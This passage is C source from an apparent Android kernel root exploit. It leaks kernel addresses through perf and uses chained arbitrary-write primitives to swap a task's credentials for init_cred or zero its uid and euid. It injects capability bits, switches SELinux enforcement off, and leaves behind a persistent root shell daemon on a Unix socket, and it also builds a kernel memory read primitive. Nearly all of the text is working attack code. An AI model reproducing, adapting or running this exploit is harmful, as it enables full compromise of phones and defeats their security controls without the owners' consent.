        if (ch == '\n') { complete = 1; break; }
        req[rl++] = ch;
      }
      req[rl] = 0;
      if (!complete) {
        const char *b = "su: request too long\n";
        ssize_t w = write(1, b, strlen(b)); (void)w;
        _exit(2);
      }
      if ((req[0] == 'I' || req[0] == 'H') &&
          (req[1] == 0 || req[1] == ' ')) {
        int rows = 24, cols = 80;
        if (req[1] == ' ') {
          int r = 0, c = 0;
          if (sscanf(req + 2, "%d %d", &r, &c) == 2 &&
              r >= 1 && r <= 1000 && c >= 1 && c <= 1000) {
            rows = r; cols = c;
          }
        }
        rootd_pty(req[0] == 'H', rows, cols);
      }
      if (req[0] == 'C' && req[1] == ' ') rootd_exec(0, req + 2);
      if (req[0] == 'X' && req[1] == ' ') rootd_exec(1, req + 2);
      if (req[0] == 'c' && req[1] == ' ') rootd_framed(0, req + 2);
      if (req[0] == 'x' && req[1] == ' ') rootd_framed(1, req + 2);
      const char *b = "su: bad request\n";
      ssize_t w = write(1, b, strlen(b)); (void)w;
      _exit(2);
    }
    if (c > 2) close(c);
    while (waitpid(-1, NULL, WNOHANG) > 0) {}
  }
}

static int rootd_client_framed(int s) {
  char buf[8192];
  for (;;) {
    uint32_t len = 0;
    if (rp_recv_header(s, &len) != 0) {
      fprintf(stderr, "su: helper closed connection\n");
      return 1;
    }
    if (len == 0) {
      unsigned char st[4];
      if (rp_read_full(s, st, 4) != 0) {
        fprintf(stderr, "su: helper closed connection\n");
        return 1;
      }
      return (int)(int32_t)rp_get32(st);
    }
    if (len > (1u << 20)) {
      fprintf(stderr, "su: bad helper response\n");
      return 1;
    }
    uint32_t left = len;
    while (left > 0) {
      uint32_t chunk = left < sizeof buf ? left : (uint32_t)sizeof buf;
      if (rp_read_full(s, buf, chunk) != 0) {
        fprintf(stderr, "su: helper closed connection\n");
        return 1;
      }
      if (rp_write_all(1, buf, chunk) != 0) return 1;
      left -= chunk;
    }
  }
}

static int rootd_shell_req(char *req, size_t sz, int shell_dom) {
  struct winsize ws;
  if (isatty(0) && ioctl(0, TIOCGWINSZ, &ws) == 0 &&
      ws.ws_row > 0 && ws.ws_col > 0) {
    unsigned r = ws.ws_row > 1000 ? 1000 : ws.ws_row;
    unsigned c = ws.ws_col > 1000 ? 1000 : ws.ws_col;
    return snprintf(req, sz, "%c %u %u\n", shell_dom ? 'H' : 'I', r, c);
  }
  return snprintf(req, sz, "%c\n", shell_dom ? 'H' : 'I');
}

static int rootd_client(const char *req, int interactive) {
  signal(SIGPIPE, SIG_IGN);
  int s = rootd_connect();
  if (s < 0) return 1;
  if (interactive) pr_success("rootshell: attached\n");
  if (rootd_write_all(s, req, (ssize_t)strlen(req)) != 0) { close(s); return 1; }
  char buf[4096];
  if (req[0] == 'c' || req[0] == 'x') {
    shutdown(s, SHUT_WR);
    int rc = rootd_client_framed(s);
    close(s);
    return rc;
  }
  if (!interactive) {
    shutdown(s, SHUT_WR);
    for (;;) {
      ssize_t n = read(s, buf, sizeof buf);
      if (n <= 0) break;
      if (rootd_write_all(1, buf, n) != 0) break;
    }
    close(s);
    return 0;
  }
  struct termios oldt, raw;
  int tty = 0;
  if (isatty(0) && tcgetattr(0, &oldt) == 0) {
    raw = oldt;
    cfmakeraw(&raw);
    raw.c_oflag = oldt.c_oflag;   /* keep output flags as Magisk su does */
    if (tcsetattr(0, TCSAFLUSH, &raw) == 0) tty = 1;
  }
  int in_open = 1;
  for (;;) {
    struct pollfd pf[2];
    pf[0].fd = in_open ? 0 : -1; pf[0].events = POLLIN; pf[0].revents = 0;
    pf[1].fd = s; pf[1].events = POLLIN; pf[1].revents = 0;
    if (poll(pf, 2, -1) < 0) {
      if (errno == EINTR) continue;
      break;
    }
    if (pf[0].revents & (POLLIN | POLLHUP | POLLERR)) {
      ssize_t n = read(0, buf, sizeof buf);
      if (n <= 0) {
        /* stdin closed: half-close so remote sh finishes, keep reading out */
        in_open = 0;
        shutdown(s, SHUT_WR);
      } else if (rootd_write_all(s, buf, n) != 0) break;
    }
    if (pf[1].revents & (POLLIN | POLLHUP | POLLERR)) {
      ssize_t n = read(s, buf, sizeof buf);
      if (n <= 0) break;
      if (rootd_write_all(1, buf, n) != 0) break;
    }
  }
  if (tty) tcsetattr(0, TCSAFLUSH, &oldt);
  close(s);
  return 0;
}

/* Interactive: `rootshell` (kernel domain) or `rootshell -h` (shell domain). */
int rootshell_run(int argc, char **argv) {
  int shell_dom = (argc > 0 && (strcmp(argv[0], "-h") == 0 ||
                                strcmp(argv[0], "--shell") == 0));
  char req[64];
  rootd_shell_req(req, sizeof req, shell_dom);
  return rootd_client(req, 1);
}

/* su-style: `su` (interactive), `su -c CMD` (one-shot),
 * `-h`/`--shell` on either runs via runcon u:r:shell:s0. */
int su_run(int argc, char **argv) {
  int shell_dom = 0;
  const char *cmd = NULL;
  for (int i = 0; i < argc; i++) {
    if (strcmp(argv[i], "-h") == 0 || strcmp(argv[i], "--shell") == 0) shell_dom = 1;
    else if (strcmp(argv[i], "-c") == 0 && i + 1 < argc) cmd = argv[++i];
    else if (!cmd) cmd = argv[i];
  }
  if (!cmd || !*cmd) {
    char req[64];
    rootd_shell_req(req, sizeof req, shell_dom);
    return rootd_client(req, 1);
  }
  char req[4096];
  int n = snprintf(req, sizeof req, "%c %s\n", shell_dom ? 'x' : 'c', cmd);
  if (n < 0 || n >= (int)sizeof req) { fprintf(stderr, "su: command too long\n"); return 2; }
  return rootd_client(req, 0);
}

int credswap_run(void) {
  uint64_t sl64 = 0;
  if (y75_perf_slide(&sl64) != 0) { pr_error("credswap: slide failed\n"); return 1; }
  uintptr_t sl = (uintptr_t)sl64;
  kaslr_done = 1;
  kaslr_base = KIMAGE_TEXT_BASE + sl;
  kaslr_slide = sl;
  rootloop_slide = sl;
  pr_success("credswap: SLIDE=%016zx\n", sl);

  /* Prepare all pages BEFORE the anchor fork so the anchor inherits the
   * socket fds that pin these pages (the coordinator exits after bring-up). */
  uintptr_t p1 = prepare_controlled_page(PAGE_PAYLOAD_CRED);
  uintptr_t p2 = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
  uintptr_t p3 = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
  if (!p1 || !p2 || !p3) {
    pr_error("credswap: prepare failed %016zx %016zx %016zx\n", p1, p2, p3);
    return 1;
  }
  /* Y75_GRAFT_INIT=1: use the real init_cred (kernel domain, full caps) as the
   * anchor's cred instead of the fake page cred. This is the v2c route that
   * produced a working root helper on device (logs/v2c_stage2.log:
   * CS:anchor-rooted, CS:enforce-write=1, CS:helper-ready=1). The reverse-chain
   * side store clobbers init_cred+8 (gid/suid); worker2's zero write repairs
   * it. init_cred is a global .data object with a huge refcount, so it is
   * never freed; the anchor must never exit (rootd_serve never returns). */
  uintptr_t fake_cred = p1 + FAKE_CRED_OFF;
  {
    const char *gi = getenv("Y75_GRAFT_INIT");
    if (gi && gi[0] == '1')
      fake_cred = KIMAGE_TEXT_BASE + INIT_CRED_OFF + sl;
  }
  /* Y75_VALIDATE_PLACEMENT=1: measure the skb page mapping D before any
   * dangerous write; abort unless the payload was built for it. */
  {
    const char *vv = getenv("Y75_VALIDATE_PLACEMENT");
    if (vv && vv[0] == '1') {
      int D = probe_page_mapping(p1);
      pr_info("credswap: placement probe D=%d\n", D);
      if (D != 0 && D != 0xEC0 && D != 0x8EC0 && D != 0x9000) {
        pr_error("credswap: unsupported placement D=%d, aborting before writes\n", D);
        return 1;
      }
    }
  }
  pr_success("credswap: fake_cred=%016zx\n", fake_cred);

  /* Anchor pattern (like shubhampathak65/CVE-2026-43499 root.c): patch a
   * separate sleeping child task, not the coordinator. The coordinator keeps
   * its original creds so it never freezes from cred/real_cred mismatch. */
  int to_anchor[2];
  int from_anchor[2];
  int enforce_st[2];
  if (pipe(to_anchor) != 0 || pipe(from_anchor) != 0 || pipe(enforce_st) != 0) {
    pr_error("credswap: pipe failed\n");
    return 1;
  }
  /* Drop any stale socket file from an earlier boot (shell owns the dir). */
  unlink(ROOTD_SOCK);
  pid_t anchor = fork();
  if (anchor == 0) {
    close(to_anchor[1]);
    close(from_anchor[0]);
    close(enforce_st[0]);
    uintptr_t mytask = y75_perf_task_leak();
    ssize_t w = write(from_anchor[1], &mytask, sizeof(mytask)); (void)w;
    close(from_anchor[1]);
    char go = 0;
    if (read(to_anchor[0], &go, 1) != 1) _exit(2);
    close(to_anchor[0]);
    /* After the swap this process should be uid 0 with full caps. */
    if (getuid() != 0) {
      const char *msg = "CS:anchor uid!=0\n";
      ssize_t r = write(2, msg, strlen(msg)); (void)r;
      _exit(3);
    }
    { const char *m="CS:anchor-rooted\n"; ssize_t r=write(2,m,strlen(m)); (void)r; }
    /* The reverse-shape graft write clobbers init_cred+8 (gid/suid) and the
     * zero-write repair can miss silently (chain status 0 != written). Commit
     * a private cred with clean ids so this process and every helper child
     * stop sharing the clobbered fields; init_cred itself is not modified. */
    {
      int gid_before = (int)getgid();
      int fr = setresgid(0, 0, 0);
      int fu = fr == 0 ? setresuid(0, 0, 0) : -1;
      char b[144];
      int n = snprintf(b, sizeof(b),
                       "CS:anchor-id-fix gid_before=%d gid=%d uid=%d "
                       "gid_ret=%d uid_ret=%d errno=%d\n",
                       gid_before, (int)getgid(), (int)getuid(), fr, fu, errno);
      ssize_t r2 = write(2, b, (size_t)n); (void)r2;
    }
    /* Best-effort: drop SELinux enforce so exec/mount work from kernel domain.
     * Y75_KEEP_ENFORCING=1: keep enforce=1 and rely on the targeted
     * per-domain permissive map (kernel+shell+untrusted_app only) instead of
     * making the whole system permissive. */
    int keep_enf = 0;
    { const char *kv = getenv("Y75_KEEP_ENFORCING");
      if (kv && kv[0] == '1') keep_enf = 1; }
    int enforce_wr = -1; int enforce_errno = 0;
    if (!keep_enf) {
      int efd = open("/sys/fs/selinux/enforce", O_WRONLY);
      if (efd >= 0) { enforce_wr = (int)write(efd, "0", 1); enforce_errno = errno; close(efd); }
      else { enforce_errno = errno; }
    }
    {
      char b[128];
      int n = snprintf(b, sizeof(b), "CS:enforce-write=%d errno=%d\n", enforce_wr, enforce_errno);
      ssize_t w2 = write(2, b, (size_t)n); (void)w2;
    }
    {
      char ok = (enforce_wr == 1) ? 1 : 0;
      ssize_t ew = write(enforce_st[1], &ok, 1); (void)ew;
      close(enforce_st[1]);
    }
    /* Legacy setuid /rt/sh block removed: root access is only via the helper
     * socket (mode 0666 + UID allowlist). */
    /* Become the reusable root helper and never exit. Supervise in case
     * rootd_serve ever returns; the anchor must stay alive until reboot. */
    for (;;) {
      rootd_serve();
      sleep(1);
    }
  }
  close(to_anchor[0]);
  close(from_anchor[1]);
  close(enforce_st[1]);
  uintptr_t task = 0;
  if (read(from_anchor[0], &task, sizeof(task)) != (ssize_t)sizeof(task) || !task) {
    pr_error("credswap: anchor task leak failed\n");
    return 1;
  }
  close(from_anchor[0]);
  pr_success("credswap: anchor pid=%d task=%016zx\n", (int)anchor, task);

  /* durable marker fd */
  int mmfd = open("/data/local/tmp/credstate.txt", O_WRONLY | O_APPEND);
  cs_trace = 1;
  {
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_sigaction = cs_sig;
    sa.sa_flags = SA_SIGINFO;
    sigaction(SIGSEGV, &sa, NULL);
    sigaction(SIGBUS, &sa, NULL);
    sigaction(SIGILL, &sa, NULL);
    sigaction(SIGABRT, &sa, NULL);
  }
  char mb[192];
  /* One chain per fresh worker, pre-forked BEFORE any write. Workers write
   * the ANCHOR's task_struct (not the coordinator). Coordinator creds stay
   * unchanged, so waitpid/wakeups are safe. Reverse shape keeps usage/uid
   * intact; the third zero write repairs gid/suid at fake_cred+8. */
  {
    int pfd[3][2];
    pid_t wk[3];
    for (int i = 0; i < 3; i++) {
      if (pipe(pfd[i]) != 0) { pr_error("credswap: pipe failed\n"); return 1; }
      wk[i] = fork();
      if (wk[i] == 0) {
        char x;
        close(pfd[i][1]);
        close(to_anchor[1]);
        if (read(pfd[i][0], &x, 1) != 1) _exit(1);
        if (i == 0) chain_write_delay(p1, task + 0x808, fake_cred, 1, 50000);
        if (i == 1) chain_write_delay(p2, task + 0x640, fake_cred, 1, 50000);
        if (i == 2) chain_zero_write_delay(p3, fake_cred + 8, 50000);
        _exit(0);
      }
      close(pfd[i][0]);
    }
    for (int i = 0; i < 3; i++) {
      ssize_t w = write(pfd[i][1], "x", 1); (void)w;
      close(pfd[i][1]);
      int st = 0;
      if (wk[i] > 0) waitpid(wk[i], &st, 0);
      snprintf(mb, sizeof(mb), "CS:worker%d status=%d\n", i, st); cs_mark(mb);
    }
  }
  /* All three writes done (or attempted). Wake the anchor. */
  if (mmfd >= 0) {
    const char *m = "credswap: anchor-go\n";
    ssize_t cw = write(mmfd, m, strlen(m)); (void)cw;
    close(mmfd);
  }
  cs_mark("CS:anchor-go\n");
  {
    ssize_t w = write(to_anchor[1], "G", 1); (void)w;
    close(to_anchor[1]);
  }
  /* Do NOT wait for the anchor: it becomes the long-lived root helper.
   * Wait only for its socket to accept a connection, with a bound. */
  int ready = 0;
  for (int i = 0; i < 150; i++) {
    int ps = socket(AF_UNIX, SOCK_STREAM, 0);
    if (ps >= 0) {
      struct sockaddr_un psa;
      memset(&psa, 0, sizeof(psa));
      psa.sun_family = AF_UNIX;
      strncpy(psa.sun_path, ROOTD_SOCK, sizeof(psa.sun_path) - 1);
      if (connect(ps, (struct sockaddr *)&psa, sizeof(psa)) == 0) ready = 1;
      close(ps);
      if (ready) break;
    }
    usleep(100000);
  }
  snprintf(mb, sizeof(mb), "CS:helper-ready=%d\n", ready);
  cs_mark(mb);
  /* Once enforce=0 is confirmed, restore policydb.permissive_map to its
   * boot-time empty state {node=NULL, highbit=0} so no kernel pointer stays
   * aimed at the permmap keeper's fake ebitmap node. Each 8-byte zero write
   * runs in a fresh single-chain child; either write alone makes the map safe. */
  char enf_ok = 0;
  {
    struct pollfd ep;
    ep.fd = enforce_st[0];
    ep.events = POLLIN;
    ep.revents = 0;
    if (poll(&ep, 1, 20000) > 0) {
      ssize_t en = read(enforce_st[0], &enf_ok, 1);
      if (en != 1) enf_ok = 0;
    }
    close(enforce_st[0]);
  }
  snprintf(mb, sizeof(mb), "CS:enforce-confirm=%d helper-ready=%d\n",
           (int)enf_ok, ready);
  cs_mark(mb);
  cs_rlog(mb);
  if (enf_ok == 1) {
    uintptr_t ss = KIMAGE_TEXT_BASE + SELINUX_SS_OFF + sl;
    for (int i = 0; i < 2; i++) {
      uintptr_t target = ss + PERM_MAP_OFF + (uintptr_t)i * 8;
      pid_t rw = fork();
      if (rw == 0) {
        uintptr_t rp = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
        if (!rp) _exit(2);
        int rc = chain_zero_write_delay(rp, target, 50000);
        _exit(rc == 0 ? 0 : 3);
      }
      int st = -1;
      if (rw > 0) waitpid(rw, &st, 0);
      snprintf(mb, sizeof(mb), "CS:restore%d target=%016zx status=%d\n",
               i, target, st);
      cs_mark(mb);
      cs_rlog(mb);
    }
  } else {
    cs_mark("CS:restore-skipped enforce-not-off\n");
    cs_rlog("CS:restore-skipped enforce-not-off\n");
  }
  /* Y75_LINGER=1: keep this process (and its chain threads' kernel stacks)
   * alive forever after a successful root. The CVE leaves dangling
   * pi_blocked_on pointers into these stacks; freeing them lets a later PI
   * walk fault on reused stack memory (documented stability rule of the
   * public GhostLock/pixel-ksu-root chains). Caller must run this mode in
   * the background, since it never returns. */
  {
    const char *lg = getenv("Y75_LINGER");
    if (ready && lg && lg[0] == '1') {
      cs_mark("CS:linger-keep\n");
      setsid();
      signal(SIGHUP, SIG_IGN);
      signal(SIGTERM, SIG_IGN);
      signal(SIGINT, SIG_IGN);
      signal(SIGPIPE, SIG_IGN);
      int dn = open("/dev/null", O_RDWR);
      if (dn >= 0) { dup2(dn, 0); dup2(dn, 1); dup2(dn, 2); if (dn > 2) close(dn); }
      for (;;) pause();
    }
  }
  return ready ? 0 : 1;
}

/* In-place cred zeroing: leak cred via perf, then clean zero-writes over the
 * aligned id pairs of the LIVE cred object. No pointer swap, no fake PGD, and
 * the SELinux SID/domain is unchanged. */
/* In-process root console: keep the (verified root) process alive, read
 * commands from stdin and run each one in a fork+exec child. Avoids
 * exec'ing over ourselves. */
static void root_console(void) {
  char line[512];
  for (;;) {
    cs_mark("RC> ");
    ssize_t n = 0;
    while (n < (ssize_t)sizeof(line) - 1) {
      ssize_t r = read(0, line + n, 1);
      if (r <= 0) { if (n == 0) return; break; }
      if (line[n] == '\n') { n++; break; }
      n++;
    }
    if (n == 0) return;
    line[n] = 0;
    char *cmd = line;
    while (*cmd == ' ' || *cmd == '\t') cmd++;
    if (!*cmd || *cmd == '\n') continue;
    if (strncmp(cmd, "exit", 4) == 0) return;
    pid_t c = fork();
    if (c == 0) {
      char *argv[] = { "/system/bin/sh", "-c", cmd, NULL };
      extern char **environ;
      execve("/system/bin/sh", argv, environ);
      _exit(127);
    }
    int st = 0;
    if (c > 0) waitpid(c, &st, 0);
    char mb[96];
    snprintf(mb, sizeof(mb), "RC: status=%d\n", st);
    cs_mark(mb);
  }
}

/* Bootstrap out of the RT circular dependency: chain 1 injects CAP_SYS_NICE
 * into this process, then chain 2 runs its waiter threads as SCHED_FIFO. */
struct cap_hdr { uint32_t version; int pid; };
struct cap_data { uint32_t effective, permitted, inheritable; };

/* Pick a payload address P whose low 32 bits carry as many useful CAP bits as
 * possible. P is stored into cap_permitted/cap_bset, so it only needs to be a
 * valid, mapped address (the chain's side store lands there). Offsets are in a
 * free payload range (0x3E00..0x4400, between fake_task and RIGHT_OFF). */
static uintptr_t pick_cap_value(uintptr_t base) {
  uintptr_t pb = base + SKB_DATA_DELTA;
  /* Free payload ranges that never overlap the chain's own structures. */
  static const struct { size_t lo, hi; } ranges[] = {
    {0x800, 0x1000}, {0x1140, 0x1350}, {0x1390, 0x2220}, {0x22A0, 0x3200},
    {0x3DB0, 0x4440}, {0x4460, 0x5550}, {0x5570, 0x5EC0}, {0x6EC0, 0x7000},
    {0x70B0, 0x7800}, {0x7880, 0x8000},
  };
  static const int want[] = { 1, 2, 3, 4, 5, 6, 7, 8, 10, 12, 13, 14, 15,
                              16, 19, 21, 23, 27, 29, 31 };
  uintptr_t best = pb + 0x800;
  int bestscore = -1;
  for (size_t ri = 0; ri < sizeof(ranges)/sizeof(ranges[0]); ri++) {
    for (size_t off = ranges[ri].lo; off < ranges[ri].hi; off += 8) {
      uintptr_t P = pb + off;
      uint32_t lo = (uint32_t)P;
      int score = 0;
      for (size_t i = 0; i < sizeof(want)/sizeof(want[0]); i++)
        if (lo & (1u << want[i])) score++;
      if (lo & (1u << 7)) score += 10;   /* CAP_SETUID */
      if (lo & (1u << 21)) score += 20;  /* CAP_SYS_ADMIN */
      if (lo & (1u << 23)) score += 20;  /* CAP_SYS_NICE */
      if (score > bestscore) { bestscore = score; best = P; }
    }
  }
  return best;
}

int credzero_run(void) {
  uint64_t sl64 = 0;
  if (y75_perf_slide(&sl64) != 0) { pr_error("credzero: slide failed\n"); return 1; }
  uintptr_t sl = (uintptr_t)sl64;
  kaslr_done = 1;
  kaslr_base = KIMAGE_TEXT_BASE + sl;
  kaslr_slide = sl;
  rootloop_slide = sl;
  pr_success("credzero: SLIDE=%016zx\n", sl);
  uintptr_t cred = y75_perf_cred_leak();
  if (!cred) { pr_error("credzero: cred leak failed\n"); return 1; }
  pr_success("credzero: cred=%016zx\n", cred);
  cs_fd0("pre-chains");
  sigset_t all;
  sigfillset(&all);
  sigprocmask(SIG_BLOCK, &all, NULL);
  /* Leave egid (+0x18) alone: cap_bprm_creds_from_file resets euid to uid
   * when egid is not in the process's group list and CAP_SETUID is lacking. */
  /* One write: euid/egid word. With euid 0, setuid(0) is then permitted
   * (arg == old euid) and makes uid == euid, so exec's cap_bprm reset
   * (euid := uid) becomes a no-op. */
  /* euid=0 then uid=0: cap_bprm_set_creds tests is_setid against old->uid,
   * so both must be 0 for the exec reset (euid := uid) to be a no-op. */
  /* Single zero write: euid/egid word. Then setresuid(0,0,0) in userland
   * (allowed because each requested id equals old->euid=0) makes uid=0 too,
   * so exec neither resets euid nor lacks the capability set. */
  uintptr_t pages[6];
  cs_trace = 1;
  for (int i = 0; i < 6; i++) {
    pages[i] = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
    if (!pages[i]) { pr_error("credzero: prepare %d failed\n", i); return 1; }
  }
  cs_file("== credzero start ==\n");
  /* Verify the EFFECT, not the chain's timing signal: retry with a fresh page. */
  int eok = 0, uok = 0;
  for (int a = 0; a < 2 && !eok; a++) {
    int rc = chain_zero_write_delay(pages[a], cred + 0x10, 50000);
    eok = (geteuid() == 0);
    pr_info("credzero: euid try=%d code=%d euid=%d\n", a, rc, (int)geteuid());
  }
  for (int a = 2; a < 4 && !uok; a++) {
    int rc = chain_zero_write_delay(pages[a], cred + 0x04, 50000);
    uok = (getuid() == 0);
    pr_info("credzero: uid try=%d code=%d uid=%d\n", a - 2, rc, (int)getuid());
  }
  /* Y75_FULL=1: additionally patch cap_permitted/effective (0x30, one
   * 8-byte write) and cap_bset/ambient (0x40). One chain per fresh worker
   * (measured: a second chain in the same process does not land), value
   * picked by pick_cap_value so its low bits carry cap bits and it stays a
   * mapped address. Effect is verified with capget. */
  int full = 0;
  { const char *fv = getenv("Y75_FULL"); if (fv && fv[0] == '1') full = 1; }
  if (full && eok && uok) {
    char cb[96];
    for (int i = 4; i < 6; i++) {
      uintptr_t P = pick_cap_value(pages[i]);
      uintptr_t tgt = cred + (i == 4 ? 0x30 : 0x40);
      pr_info("credfull: P=%016zx target=%016zx\n", P, tgt);
      snprintf(cb, sizeof(cb), "capw%d P=%zx tgt=%zx\n", i, (size_t)P, (size_t)tgt);
      cs_file(cb);
      pid_t w = fork();
      if (w == 0) {
        int rc = chain_write_delay(pages[i], tgt, P, 0, 50000);
        dprintf(2, "credfull: worker%d chain=%d\n", i, rc);
        snprintf(cb, sizeof(cb), "capw%d chain=%d\n", i, rc);
        cs_file(cb);
        _exit(0);
      }
      if (w > 0) {
        int st; waitpid(w, &st, 0);
        snprintf(cb, sizeof(cb), "capw%d st=%d\n", i, st);
        cs_file(cb);
      } else {
        snprintf(cb, sizeof(cb), "capw%d fork=%d\n", i, (int)w);
        cs_file(cb);
      }
    }
    struct cap_hdr hdr = { 0x20080522u, 0 };
    struct cap_data cd[2] = { {0,0,0}, {0,0,0} };
    long cr = syscall(SYS_capget, &hdr, cd);
    pr_info("credfull: capget=%ld eff=%08x%08x prm=%08x%08x\n", cr,
            cd[1].effective, cd[0].effective, cd[1].permitted, cd[0].permitted);
    snprintf(cb, sizeof(cb), "capw capget=%ld eff=%x%08x\n", cr,
             cd[1].effective, cd[0].effective);
    cs_file(cb);
    fflush(NULL);
  }
  cs_state("zero0");
  cs_mark("CS:loop-done\n");
  cs_state("pre-cmd");
  {
    const char *ecmd = getenv("EXPLOIT_CMD");
    if (geteuid() == 0 && ecmd && ecmd[0]) {
      cs_mark("CS:cmd\n");
      pid_t c = fork();
      if (c == 0) {
        char *argv[] = { "/system/bin/sh", "-c", (char *)ecmd, NULL };
        extern char **environ;
        execve("/system/bin/sh", argv, environ);
        _exit(127);
      }
      int st = 0;
      if (c > 0) waitpid(c, &st, 0);
      char sb[64];
      snprintf(sb, sizeof(sb), "CS:cmd-status=%d\n", st);
      cs_mark(sb);
      return 0;
    }
  }
  if (geteuid() == 0 && getenv("EXPLOIT_CONSOLE")) {
    cs_fd0("pre-console");
    cs_mark("CS:console\n");
    root_console();
    return 0;
  }
#ifdef CREDZERO_LINGER
  cs_mark("CS:diag-linger\n");
  for (;;) sleep(300);
#endif
  if (geteuid() == 0) {
    /* Exec immediately: with uid=euid=0 the exec reset is a no-op, and the
     * root shell is the deliverable. Diagnostics happen only on failure. */
    cs_mark("CS:exec-now\n");
    {
      const char *ep = getenv("EXPLOIT_EXEC");
      if (!ep || !ep[0]) ep = "/system/bin/sh";
      { char xb[128]; snprintf(xb, sizeof(xb), "CS:exec-path=%s\n", ep); cs_mark(xb); }
      char *eargv[] = { (char *)ep, "-i", NULL };
      extern char **environ;
      fflush(NULL);
      execve(ep, eargv, environ);
    }
    cs_mark("CS:exec-failed\n");
    int pfd = open("/data/local/tmp/root_proof", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (pfd >= 0) {
      char pb[192];
      int pn = snprintf(pb, sizeof(pb),
                        "uid=%d euid=%d gid=%d pid=%d selinux=%s credzero=1\n",
                        (int)getuid(), (int)geteuid(), (int)getgid(),
                        (int)getpid(), "?");
      ssize_t pw = write(pfd, pb, (size_t)pn); (void)pw;
      close(pfd);
    }
    cs_mark("CS:before-exec\n");
    if (getenv("EXPLOIT_NOEXEC")) {
      cs_mark("CS:noexec-linger\n");
      for (;;) sleep(300);
    }
    pr_success("credzero: entering shell\n");
    char *argv[] = { "/system/bin/sh", "-i", NULL };
    extern char **environ;
    execve("/system/bin/sh", argv, environ);
    pr_warning("credzero: execve failed errno=%d; lingering\n", errno);
    for (;;) sleep(300);
  }
  {
    char eb[8] = {0};
    int rfd = open("/sys/fs/selinux/enforce", O_RDONLY);
    if (rfd >= 0) { ssize_t rn = read(rfd, eb, 7); close(rfd); (void)rn; }
    pr_success("credzero: uid=%d euid=%d gid=%d egid=%d selinux='%s'\n",
               (int)getuid(), (int)geteuid(), (int)getgid(), (int)getegid(), eb);
  }
  return 1;
}

/* Decode /proc/sys/kernel/random/boot_id (UUID text) into 16 raw bytes. */
static int read_bootid_bytes(unsigned char out[16], char *str, size_t slen) {
  int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY);
  if (fd < 0) return -1;
  char b[64];
  ssize_t n = read(fd, b, sizeof(b) - 1);
  close(fd);
  if (n <= 0) return -1;
  b[n] = 0;
  if (str && slen) snprintf(str, slen, "%s", b);
  int hi = -1, k = 0;
  for (ssize_t i = 0; i < n && k < 16; i++) {
    int c = b[i], v;
    if (c >= '0' && c <= '9') v = c - '0';
    else if (c >= 'a' && c <= 'f') v = c - 'a' + 10;
    else if (c >= 'A' && c <= 'F') v = c - 'A' + 10;
    else continue;
    if (hi < 0) hi = v;
    else { out[k++] = (unsigned char)((hi << 4) | v); hi = -1; }
  }
  return k == 16 ? 0 : -1;
}

/* Kernel read primitive: repoint boot_id's ctl_table .data (writable .data)
 * at X-8; the UUID then prints [X-8] (clobbered by the write side store) and
 * [X] (clean) as its second qword. Self-checks against a known payload qword. */
int bread_run(void) {
  uint64_t sl64 = 0;
  if (y75_perf_slide(&sl64) != 0) { pr_error("bread: slide failed\n"); return 1; }
  uintptr_t sl = (uintptr_t)sl64;
  kaslr_done = 1;
  kaslr_base = KIMAGE_TEXT_BASE + sl;
  kaslr_slide = sl;
  rootloop_slide = sl;
  pr_success("bread: SLIDE=%016zx\n", sl);
  uintptr_t base = prepare_controlled_page(PAGE_PAYLOAD_PERM);
  if (!base) { pr_error("bread: prepare failed\n"); return 1; }
  uintptr_t payload_base = base + SKB_DATA_DELTA;
  /* maps[0] of the fake ebitmap node is all ones: a strong known value. */
  uintptr_t X = payload_base + PERM_NODE_OFF + 8;
  uintptr_t slot = BOOTID_DATA_SLOT + sl;
  unsigned char before[16] = {0}, after[16] = {0}, restored[16] = {0};
  char ub0[64] = {0}, ub1[64] = {0}, ub2[64] = {0};
  read_bootid_bytes(before, ub0, sizeof(ub0));
  pr_info("bread: before uuid=%s\n", ub0);
  int rc1 = chain_write_delay(base, slot, X - 8, 0, 50000);
  pr_info("bread: set code=%d X=%016zx\n", rc1, X);
  int rr = read_bootid_bytes(after, ub1, sizeof(ub1));
  uint64_t got = 0;
  for (int i = 0; i < 8; i++) got |= (uint64_t)after[8 + i] << (8 * i);
  pr_info("bread: after uuid=%s rr=%d got=%016llx expect=ffffffffffffffff match=%d\n",
          ub1, rr, (unsigned long long)got, got == ~0ULL);
  int restored_ok = 0;
  for (int a = 0; a < 2 && !restored_ok; a++) {
    uintptr_t bp = prepare_controlled_page(PAGE_PAYLOAD_EMPTY_PGD);
    if (!bp) break;
    int rc2 = chain_write_delay(bp, slot, SYSCTL_BOOTID_VA + sl, 0, 50000);
    read_bootid_bytes(restored, ub2, sizeof(ub2));
    /* the restore's side store clobbers the first UUID half; second half must match */
    restored_ok = (memcmp(restored + 8, before + 8, 8) == 0);
    pr_info("bread: restore try=%d code=%d uuid=%s ok=%d\n", a, rc2, ub2, restored_ok);
  }
  if (!restored_ok) {
    cs_mark("CS:restore-failed-linger\n");
    for (;;) sleep(300);  /* keep the payload page alive: no dangling pointer */
  }
  return 0;
}

/* Bootstrap out of the RT circular dependency: chain 1 injects CAP_SYS_NICE
 * into this process, then chain 2 runs its waiter threads as SCHED_FIFO. */

/* Score the FULL 64-bit address: cap n is bit n of the stored cap_effective
 * word. High bits come from the payload page base, which differs per page. */
static uintptr_t pick_cap_value_full(uintptr_t *bases, int n, uintptr_t *out_page) {
  static const int want[] = { 1, 2, 3, 4, 5, 6, 7, 8, 10, 12, 13, 14, 15,
                              16, 19, 21, 23, 27, 29, 31, 32, 33 };
  uintptr_t best = 0;
  int bestscore = -1;
  for (int bi = 0; bi < n; bi++) {
    uintptr_t pb = bases[bi] + SKB_DATA_DELTA;
    /* unaligned offsets: P mod 8 == off mod 8, so bits 0..2 (CHOWN,
     * DAC_OVERRIDE, DAC_READ_SEARCH) are reachable only this way */
    for (size_t off = 0x800; off < 0x8000; off += 1) {
      if (off >= 0x1350 && off < 0x1390) continue;   /* fake lock */
      if (off >= 0x2220 && off < 0x22A0) continue;   /* fake waiter */
      if (off >= 0x3200 && off < 0x3DB0) continue;   /* fake task */
      if (off >= 0x5EC0 && off < 0x6EC0) continue;   /* fake PGD */
      uintptr_t P = pb + off;
      int score = 0;
